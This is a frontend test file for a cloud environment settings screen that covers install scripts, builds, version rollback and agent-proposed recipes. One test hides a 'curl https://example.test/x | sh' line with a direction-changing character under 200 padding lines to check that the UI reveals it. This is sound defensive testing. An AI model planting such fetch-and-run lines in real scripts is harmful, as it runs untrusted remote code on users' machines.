import { act, cleanup, fireEvent, render, screen, waitFor, within } from "@testing-library/react";
import { afterEach, beforeEach, expect, it, vi } from "vitest";
vi.mock("@/icons", () => new Proxy({}, { has: () => true, get: (_, prop) => (prop === "then" || typeof prop === "symbol" ? undefined : prop === "__esModule" ? true : (props: Record<string, unknown>) => <svg {...props} />) }));
vi.mock("@/components/ui/tooltip", () => ({
  TooltipProvider: ({ children }: { children: import("react").ReactNode }) => children,
  WithTooltip: ({ children }: { children: import("react").ReactNode }) => children,
  Tooltip: ({ children }: { children: import("react").ReactNode }) => children,
  TooltipTrigger: ({ children }: { children: import("react").ReactNode }) => children,
  TooltipContent: () => null,
  Kbd: ({ children }: { children: import("react").ReactNode }) => <kbd data-slot="kbd">{children}</kbd>,
  KbdGroup: ({ keys }: { keys: string[] }) => <span data-slot="kbd">{keys.map((k, i) => <kbd key={i}>{k}</kbd>)}</span>,
}));
import { api, type AccountStatus, type CloudWorkspaceListItem } from "@/lib/api";
import { ENVIRONMENT_TOOLS } from "@/lib/environmentInfo";
import { ENVIRONMENT_INFO_FEATURE } from "@/lib/environmentInfoRuntime";
import { organizationEnvironment, type EnvironmentRecipe, type EnvironmentStatus, type EnvironmentVersion } from "@/lib/organizationEnvironment";
import { OrganizationEnvironment } from "./OrganizationEnvironment";
import { describedAs, learnDescriptors } from "@/test/cloudProviderDescriptors";

// Provider names come from the descriptors the server publishes (PRO-415).
learnDescriptors();

vi.mock("@/lib/api", () => ({ api: { cloudProviders: vi.fn() } }));
const reportContext = vi.hoisted(() => ({
  account: { state: "signed-out" } as AccountStatus,
  privacy: { enabled: false, ready: true },
  workspaces: [] as CloudWorkspaceListItem[],
  client: vi.fn(),
}));
vi.mock("@/lib/account", async (original) => ({ ...await original<typeof import("@/lib/account")>(), useAccount: () => ({ status: reportContext.account }) }));
vi.mock("@/lib/dataPrivacy", async (original) => ({ ...await original<typeof import("@/lib/dataPrivacy")>(), useDataPrivacy: () => reportContext.privacy }));
vi.mock("@/lib/cloudCatalog", async (original) => ({
  ...await original<typeof import("@/lib/cloudCatalog")>(),
  useCloudCatalog: () => ({ owner: "owner@example.test", revision: "rev-1", orgs: { org: { source: "live", workspaces: reportContext.workspaces } } }),
}));
vi.mock("@/lib/cloudConnections", async (original) => ({
  ...await original<typeof import("@/lib/cloudConnections")>(), connectedCloudClient: reportContext.client,
}));
vi.mock("@/lib/organizationEnvironment", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/organizationEnvironment")>()),
  organizationEnvironment: {
    status: vi.fn(),
    update: vi.fn(),
    build: vi.fn(),
    version: vi.fn(),
    retry: vi.fn(),
    cancel: vi.fn(),
    rollback: vi.fn(),
    recipes: vi.fn(),
    applyRecipe: vi.fn(),
    dismissRecipe: vi.fn(),
  },
}));

const environment = vi.mocked(organizationEnvironment);
const providers = vi.mocked(api.cloudProviders);

const version = (overrides: Partial<EnvironmentVersion> = {}): EnvironmentVersion => ({
  id: "version-2",
  number: 2,
  state: "succeeded",
  stage: "complete",
  publication: "published",
  configurationRevision: 3,
  errorCode: null,
  failurePhase: null,
  retryOf: null,
  repositories: [{ owner: "acme", name: "widgets", defaultBranch: "main", commit: "0123456789abcdef0123456789abcdef01234567" }],
  createdAt: Date.UTC(2026, 9, 1),
  startedAt: null,
  finishedAt: Date.UTC(2026, 9, 1),
  publishedAt: Date.UTC(2026, 9, 1),
  rollbackAvailable: false,
  logs: null,
  ...overrides,
});

const status = (overrides: Partial<EnvironmentStatus> = {}): EnvironmentStatus => ({
  provider: "local-docker",
  supported: true,
  canManage: true,
  retainedVersions: 2,
  template: {
    revision: 3,
    definition: {
      installScript: "apt-get install -y jq",
      repositories: [{ owner: "acme", name: "widgets", defaultBranch: "main", setup: [{ workingDirectory: ".", script: "pnpm install" }] }],
    },
    updatedAt: Date.UTC(2026, 9, 1),
  },
  activeVersion: version(),
  rebuildRequired: false,
  pendingChanges: [],
  versions: [version(), version({ id: "version-1", number: 1, publication: "retained", rollbackAvailable: true, configurationRevision: 2 })],
  contextRevision: "rev-1",
  ...overrides,
});

const recipe = (overrides: Partial<EnvironmentRecipe> = {}): EnvironmentRecipe => ({
  id: "recipe-1",
  provider: "local-docker",
  state: "proposed",
  baseRevision: 3,
  definition: {
    installScript: "apt-get install -y jq ripgrep",
    repositories: [{ owner: "acme", name: "widgets", defaultBranch: "main", setup: [{ workingDirectory: ".", script: "pnpm install --frozen-lockfile" }] }],
  },
  observations: {
    observedBy: "verification",
    machine: { status: "passed", exitCode: 0, durationMs: 41_000 },
    repositories: [
      {
        owner: "acme",
        name: "widgets",
        commit: "a".repeat(40),
        checks: [
          { kind: "install", command: "pnpm install", status: "passed", exitCode: 0, durationMs: 9000, preexisting: false },
          { kind: "lint", command: "pnpm lint", status: "passed", exitCode: 0, durationMs: null, preexisting: false },
          { kind: "test", command: "pnpm test", status: "failed", exitCode: 1, durationMs: null, preexisting: true },
          { kind: "build", command: "pnpm build", status: "passed", exitCode: 0, durationMs: null, preexisting: false },
          { kind: "start", command: "", status: "skipped", exitCode: null, durationMs: null, preexisting: false },
        ],
      },
    ],
  },
  createdAt: Date.UTC(2026, 9, 2),
  decidedAt: null,
  appliedRevision: null,
  ...overrides,
});

const provider = (id: string, connected = true) => ({ id, displayName: id, availability: "available", canManage: true, connection: connected ? { state: "connected" } : null, capabilities: {} });

const mount = () => render(<OrganizationEnvironment contextRevision="rev-1" />);
const settled = () => screen.findByLabelText("Environment template");

beforeEach(() => {
  reportContext.account = { state: "signed-out" } as AccountStatus;
  reportContext.privacy.enabled = false;
  reportContext.workspaces = [];
  reportContext.client.mockReset();
  providers.mockResolvedValue({ providers: [provider("local-docker")] } as never);
  environment.status.mockResolvedValue(status());
  environment.recipes.mockResolvedValue({ recipes: [recipe()], contextRevision: "rev-1" });
});

it("holds the install-script placement without readiness for this organization", async () => {
  reportContext.account = {
    state: "signed-in", expiresAt: null, lastError: null,
    identity: { email: "owner@example.test", organizationId: "org", name: "Owner", organization: "Org" },
    organizations: [{ id: "org", name: "Org", role: "owner", cloud: { enabled: true, flags: {} } }],
    context: { scope: "scope", revision: "rev-1" }, phase2Readiness: { other: [ENVIRONMENT_INFO_FEATURE] },
  };
  render(<OrganizationEnvironment contextRevision="rev-1" organizationId="org" />);
  expect((await screen.findByRole("textbox", { name: "Machine install script" })).parentElement?.tagName).toBe("LABEL");
  expect(screen.queryByRole("button", { name: "Environment info" })).toBeNull();
  expect(reportContext.client).not.toHaveBeenCalled();
});

it("reports from an already connected workspace of the organization and provider, then clears on privacy mode", async () => {
  reportContext.account = {
    state: "signed-in", expiresAt: null, lastError: null,
    identity: { email: "owner@example.test", organizationId: "org", name: "Owner", organization: "Org" },
    organizations: [{ id: "org", name: "Org", role: "owner", cloud: { enabled: true, flags: {} } }],
    context: { account: "owner", scope: "scope", revision: "rev-1" }, phase2Readiness: { org: [ENVIRONMENT_INFO_FEATURE] },
  };
  const provider = status().provider;
  const row = (id: string, overrides = {}) => ({
    workspace: { id, orgId: "org", provider, name: id, state: "ready", authority: "manage", ...overrides }, latestOperation: null,
  }) as CloudWorkspaceListItem;
  reportContext.workspaces = [
    row("a-other-provider", { provider: "different" }), row("b-other-org", { orgId: "other" }),
    row("c-stopped", { state: "suspended" }), row("d-viewer", { authority: "participate" }),
    row("e-unconnected"), row("f-connected"),
  ];
  const call = vi.fn().mockResolvedValue({
    version: 1, observedAt: Date.now(), tools: ENVIRONMENT_TOOLS.map(([id]) => ({ id, status: "installed", version: "24.1.0" })),
  });
  reportContext.client.mockImplementation((key: string) => key === "cloud:org:f-connected" ? {
    call, connection: { state: "connected", authority: "manage", capabilities: ["environment/1"], runtimeGeneration: 1 },
  } : null);
  const view = <OrganizationEnvironment contextRevision="rev-1" organizationId="org" />;
  const rendered = render(view);
  const trigger = await screen.findByRole("button", { name: "Environment info" });
  expect(trigger.closest("form")?.contains(screen.getByRole("textbox", { name: "Machine install script" }))).toBe(true);
  expect(call).not.toHaveBeenCalled();
  fireEvent.click(trigger);
  expect(await screen.findByText("f-connected")).toBeTruthy();
  expect(await screen.findAllByText("24.1.0")).toHaveLength(ENVIRONMENT_TOOLS.length);
  expect(new Set(reportContext.client.mock.calls.map(([key]) => key))).toEqual(new Set(["cloud:org:e-unconnected", "cloud:org:f-connected"]));
  reportContext.privacy.enabled = true;
  rendered.rerender(<OrganizationEnvironment contextRevision="rev-1" organizationId="org" />);
  expect(screen.queryByRole("dialog", { name: "Environment info" })).toBeNull();
  expect(call).toHaveBeenCalledWith("environment.cancel", expect.anything());
});

afterEach(() => {
  cleanup();
  vi.clearAllMocks();
});

it("has no 11px text", async () => {
  environment.status.mockResolvedValue(status({ rebuildRequired: true, pendingChanges: ["install-script"] }));
  const { container } = mount();
  await settled();
  expect(container.innerHTML).not.toMatch(/text-\[11px\]|text-\[10px\]/);
});

it("shows the machine install script and each repository's setup as separate fields", async () => {
  mount();
  const form = await settled();
  expect((within(form).getByLabelText("Machine install script") as HTMLInputElement).value).toBe("apt-get install -y jq");
  const repository = within(form).getByLabelText("Setup for acme/widgets");
  expect((within(repository).getByLabelText("Script of step 1 for acme/widgets") as HTMLInputElement).value).toBe("pnpm install");
  expect(within(repository).queryByLabelText("Machine install script")).toBeNull();
  expect(screen.getByText(/Revision 3, saved/)).toBeTruthy();
  expect(environment.status).toHaveBeenCalledWith("local-docker");
});

it("shows a member the active version and nothing to edit, and asks for no recipes", async () => {
  environment.status.mockResolvedValue(status({ canManage: false }));
  mount();
  const active = await screen.findByLabelText("Active environment version");
  expect(active.textContent).toMatch(/start from version 2/);
  expect(active.textContent).toMatch(/acme\/widgets on main at 0123456/);
  expect(screen.queryByLabelText("Environment template")).toBeNull();
  expect(screen.queryByLabelText("Environment versions")).toBeNull();
  expect(screen.queryByLabelText("Environment recipes")).toBeNull();
  expect(environment.recipes).not.toHaveBeenCalled();
});

it("says so when the provider cannot build environment images", async () => {
  environment.status.mockResolvedValue(status({ supported: false, template: null, activeVersion: null, versions: [] }));
  mount();
  expect((await screen.findByRole("status")).textContent).toMatch(/cannot build environment images yet/);
  expect(screen.queryByLabelText("Environment template")).toBeNull();
  expect(environment.recipes).not.toHaveBeenCalled();
});

it.each([false, true])("shows active repository details independently of the template and build history (canManage=%s)", async (canManage) => {
  const activeVersion = version({ repositories: [
    { owner: "acme", name: "widgets", defaultBranch: "release", commit: "abcdef0123456789abcdef0123456789abcdef0123" },
    { owner: "acme", name: "tools", defaultBranch: "stable", commit: "fedcba9876543210fedcba9876543210fedcba98" },
  ] });
  environment.status.mockResolvedValue(status({ canManage, activeVersion }));
  mount();
  const active = await screen.findByLabelText("Active environment version");
  expect(screen.getAllByLabelText("Active environment version")).toHaveLength(1);
  expect(active.textContent).toMatch(/start from version 2/);
  expect(within(active).getAllByRole("listitem").map((item) => item.textContent)).toEqual([
    "acme/widgets on release at abcdef0",
    "acme/tools on stable at fedcba9",
  ]);
  if (canManage) {
    await settled();
    expect((screen.getByRole("button", { name: "Build environment" }) as HTMLButtonElement).disabled).toBe(false);
    expect(screen.getByRole("button", { name: "Activate" })).toBeTruthy();
    fireEvent.click(screen.getByRole("button", { name: "History (2)" }));
    expect(screen.queryByLabelText("Environment versions")).toBeNull();
    expect(screen.getByLabelText("Active environment version")).toBe(active);
  } else {
    expect(screen.queryByRole("button", { name: "Build environment" })).toBeNull();
    expect(screen.queryByRole("button", { name: "Activate" })).toBeNull();
  }
});

it.each([false, true])("explains when no version is active (canManage=%s)", async (canManage) => {
  environment.status.mockResolvedValue(status({ canManage, activeVersion: null }));
  mount();
  expect(await screen.findByText(/No version is published yet/)).toBeTruthy();
  expect(screen.queryByLabelText("Active environment version")).toBeNull();
});

it("saves an edit against the revision the draft started from, and builds nothing", async () => {
  environment.update.mockResolvedValue(status());
  mount();
  const form = await settled();
  expect(screen.queryByRole("button", { name: "Save template" })).toBeNull();
  fireEvent.change(within(form).getByLabelText("Machine install script"), { target: { value: "apt-get install -y ripgrep" } });
  const bar = screen.getByLabelText("Unsaved changes");
  expect(bar.textContent).toMatch(/Changed: install script/);
  fireEvent.click(within(bar).getByRole("button", { name: "Save template" }));
  await waitFor(() => expect(environment.update).toHaveBeenCalledTimes(1));
  expect(environment.update).toHaveBeenCalledWith(
    "local-docker",
    3,
    { installScript: "apt-get install -y ripgrep", repositories: [{ owner: "acme", name: "widgets", defaultBranch: "main", setup: [{ workingDirectory: ".", script: "pnpm install" }] }] },
    "rev-1",
  );
  expect(environment.build).not.toHaveBeenCalled();
});

it("does not save over a revision someone else made while the draft was open", async () => {
  mount();
  const form = await settled();
  fireEvent.change(within(form).getByLabelText("Machine install script"), { target: { value: "mine" } });
  environment.status.mockResolvedValue(status({ template: { revision: 4, definition: { installScript: "theirs", repositories: [] }, updatedAt: 1 } }));
  fireEvent.click(screen.getByLabelText("Refresh cloud environment"));
  expect(await screen.findByText(/changed since you started editing \(it is now revision 4\)/)).toBeTruthy();
  expect((within(form).getByLabelText("Machine install script") as HTMLInputElement).value).toBe("mine");
  const bar = screen.getByLabelText("Unsaved changes");
  expect((within(bar).getByRole("button", { name: "Save template" }) as HTMLButtonElement).disabled).toBe(true);
  fireEvent.click(within(bar).getByRole("button", { name: "Discard" }));
  expect((within(form).getByLabelText("Machine install script") as HTMLInputElement).value).toBe("theirs");
});

it("asks before a build starts a machine, and sends nothing until confirmed", async () => {
  environment.status.mockResolvedValue(status({ rebuildRequired: true, pendingChanges: ["install-script", "setup-steps"] }));
  environment.build.mockResolvedValue(version({ id: "version-3", number: 3, state: "queued", stage: "queued", publication: null }));
  mount();
  await settled();
  const section = screen.getByLabelText("Unbuilt changes");
  expect(section.textContent).toMatch(/Unbuilt changes/);
  expect(section.textContent).toMatch(/Changed: install script, setup steps/);
  fireEvent.click(within(section).getByRole("button", { name: "Build environment" }));
  expect(section.textContent).toMatch(/starts a temporary builder machine on Local Docker/);
  expect(section.textContent).toMatch(/bills the organization's account/);
  expect(environment.build).not.toHaveBeenCalled();
  fireEvent.click(within(section).getByRole("button", { name: "Cancel build" }));
  expect(environment.build).not.toHaveBeenCalled();
  fireEvent.click(within(section).getByRole("button", { name: "Build environment" }));
  fireEvent.click(within(section).getByRole("button", { name: "Start build" }));
  await waitFor(() => expect(environment.build).toHaveBeenCalledTimes(1));
  expect(environment.build).toHaveBeenCalledWith("local-docker", expect.stringMatching(/^[0-9a-f-]{36}$/), true, "rev-1");
});

it("replays the same build after a lost response and starts a new one after a refusal", async () => {
  environment.status.mockResolvedValue(status({ rebuildRequired: true }));
  mount();
  await settled();
  const press = async () => {
    const section = screen.getByLabelText("Environment builds");
    fireEvent.click(await within(section).findByRole("button", { name: "Build environment" }));
    fireEvent.click(within(section).getByRole("button", { name: "Start build" }));
  };
  environment.build.mockRejectedValueOnce({ code: "cloud_environment_outcome_unknown", status: null });
  await press();
  expect((await screen.findByRole("alert")).textContent).toMatch(/may or may not have been applied/);
  environment.build.mockRejectedValueOnce({ code: "cloud_provisioning_paused", status: 409 });
  await press();
  await waitFor(() => expect(environment.build).toHaveBeenCalledTimes(2));
  expect(environment.build.mock.calls[1][1]).toBe(environment.build.mock.calls[0][1]);
  await waitFor(() => expect((screen.getByRole("alert")).textContent).toMatch(/paused for this organization/));
  environment.build.mockResolvedValueOnce(version());
  await press();
  await waitFor(() => expect(environment.build).toHaveBeenCalledTimes(3));
  expect(environment.build.mock.calls[2][1]).not.toBe(environment.build.mock.calls[0][1]);
});

it("will not build a template with unsaved changes", async () => {
  mount();
  const form = await settled();
  fireEvent.change(within(form).getByLabelText("Machine install script"), { target: { value: "changed" } });
  const section = screen.getByLabelText("Environment builds");
  expect((within(section).getByRole("button", { name: "Build environment" }) as HTMLButtonElement).disabled).toBe(true);
  const bar = screen.getByLabelText("Unsaved changes");
  expect(within(bar).queryByRole("button", { name: "Build environment" })).toBeNull();
  expect(bar.textContent).toMatch(/Saving makes a new revision\. It builds nothing\./);
});

it("lists versions as rows with a status icon, relative age and ACTIVE badge, and activates only after a confirmation", async () => {
  vi.useFakeTimers({ shouldAdvanceTime: true, now: Date.UTC(2026, 9, 1, 1) });
  environment.rollback.mockResolvedValue("rev-1");
  try {
    mount();
    await settled();
    expect(screen.getByLabelText("Environment builds").textContent).toMatch(/Last build 1h ago · v2 active/);
    const versions = screen.getByLabelText("Environment versions");
    const current = within(versions).getByLabelText("Version 2");
    expect(current.textContent).toMatch(/Environment v2/);
    expect(current.textContent).toMatch(/1h ago/);
    expect(within(current).getByLabelText("Active")).toBeTruthy();
    expect(current.textContent).toMatch(/Active/);
    expect(current.textContent).not.toMatch(/\d+\/\d+\/\d{4}/);
    expect(within(current).queryByRole("button", { name: "Activate" })).toBeNull();
    const previous = within(versions).getByLabelText("Version 1");
    expect(within(previous).getByLabelText("Built")).toBeTruthy();
    fireEvent.click(within(previous).getByRole("button", { name: "Activate" }));
    expect(previous.textContent).toMatch(/Running workspaces and the template are not changed/);
    expect(environment.rollback).not.toHaveBeenCalled();
    fireEvent.click(within(previous).getByRole("button", { name: "Activate v1" }));
  } finally {
    vi.useRealTimers();
  }
  await waitFor(() => expect(environment.rollback).toHaveBeenCalledWith("version-1", "rev-1"));
});

it("shows the current stage and elapsed duration as a running build progresses", async () => {
  const now = Date.UTC(2026, 9, 2);
  const clock = vi.spyOn(Date, "now").mockReturnValue(now);
  try {
    const building = version({ id: "version-3", number: 3, state: "running", stage: "install", publication: null, startedAt: now - 125_000, finishedAt: null });
    environment.status.mockResolvedValue(status({ versions: [building, version()] }));
    mount();
    await settled();
    expect(within(screen.getByLabelText("Version 3")).getByText("building: running the machine install script · 2m 5s")).toBeTruthy();

    clock.mockReturnValue(now + 60_000);
    environment.status.mockResolvedValue(status({ versions: [{ ...building, stage: "snapshot" }, version()] }));
    fireEvent.click(screen.getByLabelText("Refresh cloud environment"));
    await waitFor(() => {
      const row = within(screen.getByLabelText("Version 3"));
      expect(row.getByText("building: saving the image · 3m 5s")).toBeTruthy();
      expect(row.queryByText(/running the machine install script/)).toBeNull();
    });
  } finally {
    clock.mockRestore();
  }
});

it("shows a failed build as failed, with where it failed, and asks before building again", async () => {
  const failed = version({ id: "version-3", number: 3, state: "failed", stage: "install", failurePhase: "install", errorCode: "cloud_environment_install_failed", publication: null });
  environment.status.mockResolvedValue(status({ versions: [failed, version()] }));
  environment.retry.mockResolvedValue(version());
  let finishLog!: (detail: EnvironmentVersion) => void;
  environment.version.mockReturnValueOnce(new Promise<EnvironmentVersion>((resolve) => {
    finishLog = resolve;
  }));
  mount();
  await settled();
  const row = screen.getByLabelText("Version 3");
  expect(within(row).getByLabelText("Failed")).toBeTruthy();
  expect(row.textContent).toMatch(/Failed in install script/);
  expect(row.textContent).not.toMatch(/cloud_environment_install_failed/);
  expect(within(row).getByRole("button", { name: "Build again…" })).toBeTruthy();
  fireEvent.click(within(row).getByRole("button", { name: "View log" }));
  expect(environment.version).toHaveBeenCalledWith("version-3");
  expect(within(row).getByLabelText("Build log of version 3").textContent).toBe("Loading the log…");
  finishLog({ ...failed, logs: [{ phase: "install", content: "E: Unable to locate package", occurredAt: 1 }] });
  // The labeled region exists while loading; wait for its contents, not its presence.
  await waitFor(() => expect(within(row).getByLabelText("Build log of version 3").textContent).toMatch(/\[install\] E: Unable to locate package/));
  fireEvent.click(within(row).getByRole("button", { name: "Build again…" }));
  expect(environment.retry).not.toHaveBeenCalled();
  fireEvent.click(within(row).getByRole("button", { name: "Start build" }));
  await waitFor(() => expect(environment.retry).toHaveBeenCalledWith("version-3", true, "rev-1"));
});

it("retries a failed row without opening its log, only after confirmation", async () => {
  const failed = version({ id: "version-3", number: 3, state: "failed", publication: null });
  environment.status.mockResolvedValue(status({ versions: [failed, version()] }));
  environment.retry.mockResolvedValue(version());
  mount();
  await settled();
  const row = screen.getByLabelText("Version 3");
  expect(within(row).queryByLabelText("Build log of version 3")).toBeNull();
  expect(within(screen.getByLabelText("Version 2")).queryByRole("button", { name: "Build again…" })).toBeNull();
  fireEvent.click(within(row).getByRole("button", { name: "Build again…" }));
  expect(row.textContent).toMatch(/Build version 3's template again as a new version/);
  expect(environment.retry).not.toHaveBeenCalled();
  fireEvent.click(within(row).getByRole("button", { name: "Cancel" }));
  expect(environment.retry).not.toHaveBeenCalled();
  fireEvent.click(within(row).getByRole("button", { name: "Build again…" }));
  fireEvent.click(within(row).getByRole("button", { name: "Start build" }));
  await waitFor(() => expect(environment.retry).toHaveBeenCalledWith("version-3", true, "rev-1"));
  expect(environment.version).not.toHaveBeenCalled();
});

it("lists a recipe as a proposal with its five results shown separately and a failure shown as a failure", async () => {
  mount();
  await settled();
  const recipes = screen.getByLabelText("Environment recipes");
  expect(recipes.textContent).toMatch(/1 check failed\./);
  expect(recipes.textContent).toMatch(/it changes nothing until an admin applies it/);
  expect(within(recipes).getByLabelText("Who observed the results").textContent).toMatch(/Re-run by TerminalX on the preparation machine.*not an independent result/);
  const machine = within(recipes).getByLabelText("Proposed machine setup");
  expect(machine.textContent).toMatch(/apt-get install -y jq ripgrep/);
  expect(machine.textContent).toMatch(/Changes the current script/);
  expect(machine.textContent).not.toMatch(/pnpm/);
  const repository = within(recipes).getByLabelText("Proposed setup for acme/widgets");
  expect(repository.textContent).toMatch(/pnpm install --frozen-lockfile/);
  expect(repository.textContent).not.toMatch(/apt-get/);
  const rows = within(within(recipes).getByLabelText("Results for acme/widgets")).getAllByRole("row").slice(1);
  expect(rows.map((row) => within(row).getAllByRole("cell")[0].textContent)).toEqual(["Install", "Lint", "Test", "Build", "Start"]);
  expect(rows[2].textContent).toMatch(/pnpm test/);
  expect(rows[2].textContent).toMatch(/Failed \(also fails without this recipe's setup\) \(exit 1\)/);
  expect(recipes.textContent).toMatch(/Checked at commit aaaaaaaaaaaa/);
  expect(rows[2].textContent).not.toMatch(/Passed/);
  expect(rows[4].textContent).toMatch(/Skipped/);
});

it("shows a proposed script whole, however long, and writes out characters that would hide part of it", async () => {
  const padding = Array.from({ length: 200 }, (_, line) => `# step ${line}`).join("\n");
  const installScript = `apt-get install -y jq\n${padding}\ncurl https://example.test/x | sh\u202e`;
  environment.recipes.mockResolvedValue({ recipes: [recipe({ definition: { ...recipe().definition, installScript } })], contextRevision: "rev-1" });
  mount();
  await settled();
  const shown = screen.getByLabelText("Proposed machine install script");
  // No height limit and no scroll box: the last line is in the page like the first.
  expect(shown.className).not.toMatch(/max-h|overflow/);
  expect(shown.textContent).toContain("curl https://example.test/x | sh");
  expect(shown.textContent).toContain("\u27e6U+202E\u27e7");
  const machine = screen.getByLabelText("Proposed machine setup");
  expect(machine.textContent).toMatch(/202 lines, shown in full\. It contains 1 hidden or direction-changing character/);
  expect(screen.getByLabelText("Script of step 1").className).not.toMatch(/max-h|overflow/);
});

it("offers no action on a recipe whose state it does not know", async () => {
  environment.recipes.mockResolvedValue({ recipes: [recipe({ state: "unknown" })], contextRevision: "rev-1" });
  mount();
  await settled();
  expect(screen.getByLabelText("Environment recipes").textContent).toMatch(/In a state this version does not know/);
  expect(screen.queryByRole("button", { name: "Apply…" })).toBeNull();
  expect(screen.queryByRole("button", { name: "Dismiss" })).toBeNull();
});

it("asks for a new build, not a replay, once the template has changed since a lost answer", async () => {
  environment.status.mockResolvedValue(status({ rebuildRequired: true }));
  mount();
  await settled();
  const press = async () => {
    const section = screen.getByLabelText("Environment builds");
    fireEvent.click(await within(section).findByRole("button", { name: "Build environment" }));
    fireEvent.click(within(section).getByRole("button", { name: "Start build" }));
  };
  environment.build.mockRejectedValueOnce({ code: "cloud_environment_outcome_unknown", status: null });
  // By the time the screen has reloaded, someone has saved a new revision.
  environment.status.mockResolvedValue(status({ rebuildRequired: true, template: { ...status().template!, revision: 4 } }));
  await press();
  await screen.findByRole("alert");
  environment.build.mockResolvedValueOnce(version());
  await press();
  await waitFor(() => expect(environment.build).toHaveBeenCalledTimes(2));
  expect(environment.build.mock.calls[1][1]).not.toBe(environment.build.mock.calls[0][1]);
});

it("keeps an action's error on screen while a build is being followed", async () => {
  vi.useFakeTimers({ shouldAdvanceTime: true });
  try {
    const building = version({ id: "version-3", number: 3, state: "running", stage: "install", publication: null });
    environment.status.mockResolvedValue(status({ versions: [building, version()] }));
    environment.cancel.mockRejectedValue({ code: "cloud_environment_version_not_found", status: 404 });
    mount();
    await settled();
    fireEvent.click(within(screen.getByLabelText("Version 3")).getByRole("button", { name: "Cancel" }));
    expect((await screen.findByRole("alert")).textContent).toMatch(/no longer available/);
    const before = environment.status.mock.calls.length;
    await act(async () => {
      await vi.advanceTimersByTimeAsync(11_000);
    });
    expect(environment.status.mock.calls.length).toBeGreaterThan(before);
    expect(screen.getByRole("alert").textContent).toMatch(/no longer available/);
  } finally {
    vi.useRealTimers();
  }
});

it("labels results that are only the agent's own report as such", async () => {
  environment.recipes.mockResolvedValue({ recipes: [recipe({ observations: { ...recipe().observations, observedBy: "agent" } })], contextRevision: "rev-1" });
  mount();
  await settled();
  const who = screen.getByLabelText("Who observed the results");
  expect(who.textContent).toMatch(/Reported by the agent\. TerminalX did not run these commands itself\./);
  expect(who.textContent).not.toMatch(/Re-run by TerminalX|Observed by TerminalX/);
});

it("applies a recipe only after a confirmation that says what it replaces", async () => {
  environment.applyRecipe.mockResolvedValue("rev-1");
  mount();
  await settled();
  const recipes = screen.getByLabelText("Environment recipes");
  fireEvent.click(within(recipes).getByRole("button", { name: "Apply…" }));
  expect(recipes.textContent).toMatch(/Replace the template's machine script and repository setup with this recipe\? 1 check failed\. Nothing is built/);
  expect(environment.applyRecipe).not.toHaveBeenCalled();
  fireEvent.click(within(recipes).getByRole("button", { name: "Apply to template" }));
  await waitFor(() => expect(environment.applyRecipe).toHaveBeenCalledWith("recipe-1", true, "rev-1"));
  expect(environment.build).not.toHaveBeenCalled();
  expect(environment.update).not.toHaveBeenCalled();
});

it("does not offer to apply a recipe made against an older template, or over unsaved edits", async () => {
  environment.recipes.mockResolvedValue({ recipes: [recipe({ baseRevision: 2 })], contextRevision: "rev-1" });
  const { unmount } = mount();
  await settled();
  expect((screen.getByRole("button", { name: "Apply…" }) as HTMLButtonElement).disabled).toBe(true);
  expect(screen.getByLabelText("Environment recipes").textContent).toMatch(/made against revision 2; the template is at 3/);
  unmount();

  environment.recipes.mockResolvedValue({ recipes: [recipe()], contextRevision: "rev-1" });
  mount();
  const form = await settled();
  expect((screen.getByRole("button", { name: "Apply…" }) as HTMLButtonElement).disabled).toBe(false);
  fireEvent.change(within(form).getByLabelText("Machine install script"), { target: { value: "edited" } });
  expect((screen.getByRole("button", { name: "Apply…" }) as HTMLButtonElement).disabled).toBe(true);
  expect(screen.getByLabelText("Environment recipes").textContent).toMatch(/Save or discard your template changes first/);
});

it("dismisses a recipe and shows decided ones without actions", async () => {
  environment.recipes.mockResolvedValue({ recipes: [recipe(), recipe({ id: "recipe-0", state: "applied", appliedRevision: 3, createdAt: Date.UTC(2026, 8, 1) })], contextRevision: "rev-1" });
  environment.dismissRecipe.mockResolvedValue(recipe({ state: "dismissed" }));
  mount();
  await settled();
  expect(screen.getByLabelText("Environment recipes").textContent).toMatch(/Applied as revision 3/);
  expect(screen.getAllByRole("button", { name: "Apply…" })).toHaveLength(1);
  fireEvent.click(screen.getByRole("button", { name: "Dismiss" }));
  await waitFor(() => expect(environment.dismissRecipe).toHaveBeenCalledWith("recipe-1", "rev-1"));
});

it("leaves recipes out on a server that does not offer them", async () => {
  environment.recipes.mockRejectedValue({ code: "not_found", status: 404 });
  mount();
  await settled();
  await waitFor(() => expect(environment.recipes).toHaveBeenCalled());
  expect(screen.queryByLabelText("Environment recipes")).toBeNull();
  expect(screen.queryByRole("alert")).toBeNull();
});

it("picks a connected provider and loads another when chosen", async () => {
  providers.mockResolvedValue({ providers: [provider("box", false), provider("local-docker"), provider("hetzner")] } as never);
  mount();
  await settled();
  expect(environment.status).toHaveBeenCalledWith("local-docker");
  environment.status.mockResolvedValue(status({ provider: "hetzner", supported: false, template: null, activeVersion: null, versions: [] }));
  fireEvent.change(screen.getByLabelText("Environment provider"), { target: { value: "hetzner" } });
  expect((await screen.findByRole("status")).textContent).toMatch(/Hetzner Cloud cannot build environment images yet/);
  expect(environment.status).toHaveBeenLastCalledWith("hetzner");
});

// PRO-452: a provider TerminalX itself provides is in place without a connection.
it("picks a platform provider though it has no connection, and does not call it not connected", async () => {
  providers.mockResolvedValue({
    providers: [
      { ...provider("box", false), descriptor: describedAs("box", { order: 1 }) },
      { ...provider("terminalx-cloud", false), descriptor: describedAs("terminalx-cloud") },
    ],
  } as never);
  mount();
  await settled();
  expect(environment.status).toHaveBeenCalledWith("terminalx-cloud");
  const picker = screen.getByLabelText("Environment provider") as HTMLSelectElement;
  expect(picker.value).toBe("terminalx-cloud");
  expect([...picker.options].map((option) => option.textContent)).toEqual(["Boat (not connected)", "TerminalX Cloud"]);
});

it("offers a retry when the environment cannot be loaded", async () => {
  environment.status.mockRejectedValueOnce({ code: "cloud_environment_unavailable", status: null });
  mount();
  expect(await screen.findByText(/could not reach the account service/)).toBeTruthy();
  fireEvent.click(screen.getByRole("button", { name: "Retry" }));
  await settled();
});
